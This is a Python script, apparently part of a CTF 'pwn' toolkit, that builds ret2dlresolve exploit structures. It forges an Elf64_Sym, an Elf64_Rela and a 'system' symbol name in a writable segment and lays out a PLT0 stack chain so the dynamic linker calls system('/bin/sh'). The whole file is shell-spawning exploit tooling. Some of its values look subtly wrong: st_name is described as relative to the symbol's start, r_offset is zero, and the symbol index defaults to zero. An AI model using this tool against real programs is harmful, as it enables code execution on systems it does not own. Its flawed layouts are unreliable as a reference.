#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2dlresolve_template.py — ret2dlresolve 伪造结构模板：无 system 符号/无 libc 时让动态链接器帮你解析（CTFkit · Pwn 原创 · 第 20 轮）

没有 system 导入、也没有 libc 泄露时：在可写段伪造 Elf64_Sym + Elf64_Rela + 符号名，再跳到 PLT0 并传 reloc_arg，
动态链接器 _dl_runtime_resolve 会按伪造的 Rela 找到伪造的 Sym，解析出 system 并调用之（然后 rdi 指向 /bin/sh）。
本工具按给定 bss/符号名/sym_index 生成三块结构的精确字节布局（sym 24B + rela 24B + "name\0"），以及调用 PLT0 的 4 槽位栈布局。

用法示例：
    python scripts/pwn/ret2dlresolve_template.py --bss 0x404040 --name system --plt0 0x401020 --reloc-arg 0x64 --rdi-arg 0x404800
    python scripts/pwn/ret2dlresolve_template.py --name system --json
"""
import argparse
import json
import struct
import sys

R_X86_64_JUMP_SLOT = 7


def parse(v: str, what: str, default: int = 0):
    if v == "" or v is None:
        return default
    try:
        return int(v, 0)
    except ValueError:
        raise ValueError("%s 要是整数（0x 十六进制），收到: %r" % (what, v))


def main():
    ap = argparse.ArgumentParser(description="ret2dlresolve 伪造结构模板：生成 Elf64_Sym + Elf64_Rela + 符号名字节布局与 PLT0 栈槽位",
                                 epilog="示例: ret2dlresolve_template.py --bss 0x404040 --name system --plt0 0x401020 --reloc-arg 0x64 --json")
    ap.add_argument("--bss", default="0x404040", help="放置伪造结构的可写地址（建议 0x100 对齐）")
    ap.add_argument("--name", default="system", help="要解析的符号名（默认 system）")
    ap.add_argument("--plt0", default="0x401020", help="PLT0 地址（push [GOT+8]; jmp [GOT+16] 那条）")
    ap.add_argument("--reloc-arg", default="0", help="传给 PLT0 的 reloc_arg = (fake_rela - .rela.plt) / 24（按二进制算好填）")
    ap.add_argument("--sym-index", type=int, default=0, help="r_info 里的符号索引（默认 0）")
    ap.add_argument("--rdi-arg", default="0", help="调用解析出的函数时 rdi 的值（system 的话填 /bin/sh 地址）")
    ap.add_argument("--ret-after", default="0", help="PLT0 参数后下一步返回地址（可填 0 或 main）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    def fail(msg, code=2):
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return code

    try:
        bss = parse(a.bss, "--bss"); plt0 = parse(a.plt0, "--plt0")
        reloc_arg = parse(a.reloc_arg, "--reloc-arg"); rdi_arg = parse(a.rdi_arg, "--rdi-arg")
        ret_after = parse(a.ret_after, "--ret-after")
    except ValueError as e:
        return fail(str(e))
    if bss == 0 or plt0 == 0:
        return fail("--bss / --plt0 不能为 0")
    name_b = a.name.encode() + b"\x00"
    sym_at = bss
    rela_at = bss + 24
    str_at = bss + 48
    sym = struct.pack("<IBBHQQ", 48, 0x12, 0, 0, 0, 0)  # st_name=0x30（"system" 相对 sym 起点偏移）; GLOBAL FUNC
    rela = struct.pack("<QQq", 0, (a.sym_index << 32) | R_X86_64_JUMP_SLOT, 0)
    blob = sym + rela + name_b
    stack_slots = [
        {"index": 0, "value": "0x%x" % plt0, "what": "PLT0（push link_map; jmp _dl_runtime_resolve）"},
        {"index": 1, "value": "0x%x" % reloc_arg, "what": "reloc_arg = (fake_rela - .rela.plt)/24"},
        {"index": 2, "value": "0x%x" % ret_after, "what": "resolver 返回后回到的地址（可放 main / 0）"},
        {"index": 3, "value": "0x%x" % rdi_arg, "what": "rdi（若解析 system 则填 /bin/sh 地址）"},
    ]
    log = ["[ret2dlresolve 模板] bss=0x%x  布局：sym@0x%x(24B) rela@0x%x(24B) str@0x%x(\"%s\\0\" %d 字节)" % (bss, sym_at, rela_at, str_at, a.name, len(name_b))]
    log.append("  sym  hex: %s" % sym.hex())
    log.append("  rela hex: %s" % rela.hex())
    log.append("  blob hex (共 %d 字节): %s" % (len(blob), blob.hex()))
    for s in stack_slots:
        log.append("  stack[%d] = %-10s  %s" % (s["index"], s["value"], s["what"]))
    log.append("  提示: reloc_arg 需要从二进制里算：(fake_rela_addr - .rela.plt 基址) / 24；也可用 pwntools 的 Ret2dlresolvePayload 校验")
    payload = {"ok": True, "bss": hex(bss), "sym_addr": hex(sym_at), "rela_addr": hex(rela_at), "str_addr": hex(str_at),
               "sym_hex": sym.hex(), "rela_hex": rela.hex(), "blob_hex": blob.hex(), "blob_size": len(blob),
               "stack_slots": stack_slots, "plt0": hex(plt0), "reloc_arg": hex(reloc_arg)}
    print(json.dumps(payload, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
    return 0


if __name__ == "__main__":
    sys.exit(main())